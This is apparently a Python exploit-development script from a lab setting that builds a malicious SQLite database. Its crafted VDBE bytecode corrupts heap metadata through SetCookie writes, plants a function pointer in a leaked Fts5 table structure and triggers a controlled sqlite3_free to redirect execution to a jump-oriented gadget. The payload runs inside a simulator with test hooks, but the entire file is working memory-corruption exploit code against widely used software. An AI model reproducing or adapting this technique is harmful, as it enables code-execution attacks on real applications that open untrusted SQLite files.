#!/usr/bin/env python3
"""exp_ff.py - FIRST controlled sqlite3_free after the xFree swap.

Payload (901 bytes, 25 aOp slots; trampoline Goto(8) in slots 0..7):
  slot 8  SetCookie(2, 301, dyn)       pivot MemPage.aData low32 -> leaked ft + 0x14
  slot 9  SetCookie(2, 0,   dyn=fn.lo) arm (idx==0) + write dword 0 of scratch
  slot 10 SetCookie(2, 1,   fn.hi)
  slot 11 SetCookie(2, 2,   x0.lo)
  slot 12 SetCookie(2, 3,   x0.hi)    scratch = 16 bytes at leaked Fts5FullTable + 0x38
  slot 13 OP_Blob  p1=40 p2=1 p4=dyn (leak+0x20) -> r1 = 40 static bytes
  slot 14 OP_Concat p1=1 p2=1 p3=1     -> r1 = dynamic 80-byte copy (zMalloc)
  slot 15 OP_Move  p1=0 p2=1 p3=1      -> sqlite3VdbeMemRelease(r1) -> sqlite3_free(buffer)
  slot 16 OP_Halt

The freed 80-byte buffer holds [fn][x0] at +0x18/+0x20 (copied from the
scratch), so the lab hook (gadget 0x19e913078 semantics) fires at n=1.
"""
import os, struct, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

TARGET_OFF = 0x38      # scratch: Fts5FullTable + 0x38 (pSortCsr / iSavepoint / pad)
BLOB_LEN = 1250        # > lookaside.sz (1200) so the Concat buffer goes through nb_malloc/sqlite3_free
BLOB_PTR_OFF = 0x20    # OP_Blob P4 = leak + 0x20  (so blob+0x18 == leak+0x38)


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def make_payload(fn_addr, x0, scratch_off=TARGET_OFF, blob_off=BLOB_PTR_OFF):
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=0))            # slot 8 (P3 dyn)
    words = [(fn_addr >> (32 * i)) & 0xffffffff for i in range(2)] + \
            [(x0 >> (32 * i)) & 0xffffffff for i in range(2)]
    for i, v in enumerate(words):
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(v)))  # slots 9..12
    ops.append(op('Blob', p1=BLOB_LEN, p2=1, p4type=-1, p4=0))  # slot 13 (P4 dyn)
    ops.append(op('Concat', p1=1, p2=1, p3=1))                  # slot 14
    ops.append(op('Move', p1=0, p2=1, p3=1))                    # slot 15
    ops.append(op('Halt'))                                      # slot 16
    return mkprog.make_payload(ops)


def patches(scratch_off=TARGET_OFF, blob_off=BLOB_PTR_OFF):
    return [(8 * 40 + 12, 4, gen_ff.dyn_low32_plus(scratch_off - 36)),
            (13 * 40 + 16, 8, gen_ff.dyn_ptr_le(blob_off))]


def run(tag='ff1', x0=0x1122334455667788, trace=1, call=1, target_off=TARGET_OFF, blob_off=BLOB_PTR_OFF, fn_addr=None):
    fn = common.sym('nb_jop_target') if fn_addr is None else fn_addr
    pay = make_payload(fn, x0, target_off, blob_off)
    ok, est, out = check_framing(pay)
    print('nb_jop_target=%#x x0=%#x framing(placeholder)=%s est=%d outlen=%d' % (fn, x0, ok, est, len(out)))
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, patches(target_off, blob_off))
    env = dict(os.environ, NB_JOP_ARM='1', NB_JOP_CALL=str(call), NB_JOP_TRACE=str(trace),
               NB_JOP_MAX='8', NB_SETCOOKIE='1', NB_FTSTAB='1', NB_FF_TRACE='1')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=120)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    print('=== %s exit=%d' % (tag, p.returncode))
    keys = ('NBJOP_ARMED', 'NBFF_OP', 'NBJOP_FREE', 'NBJOP_CALL', 'NBJOP_TARGET', 'NBJOP_SUMMARY',
            'NBSEGV ', 'NBSETCOOKIE', 'VACUUM main INTO')
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in keys):
            print(' ', l[:260])
    return p


if __name__ == '__main__':
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument('tag', nargs='?', default='ff1')
    ap.add_argument('--call', type=int, default=1)
    ap.add_argument('--target-off', type=lambda x: int(x, 0), default=TARGET_OFF)
    ap.add_argument('--blob-off', type=lambda x: int(x, 0), default=BLOB_PTR_OFF)
    ap.add_argument('--x0', type=lambda x: int(x, 0), default=0x1122334455667788)
    a = ap.parse_args()
    run(tag=a.tag, x0=a.x0, call=a.call, target_off=a.target_off, blob_off=a.blob_off)
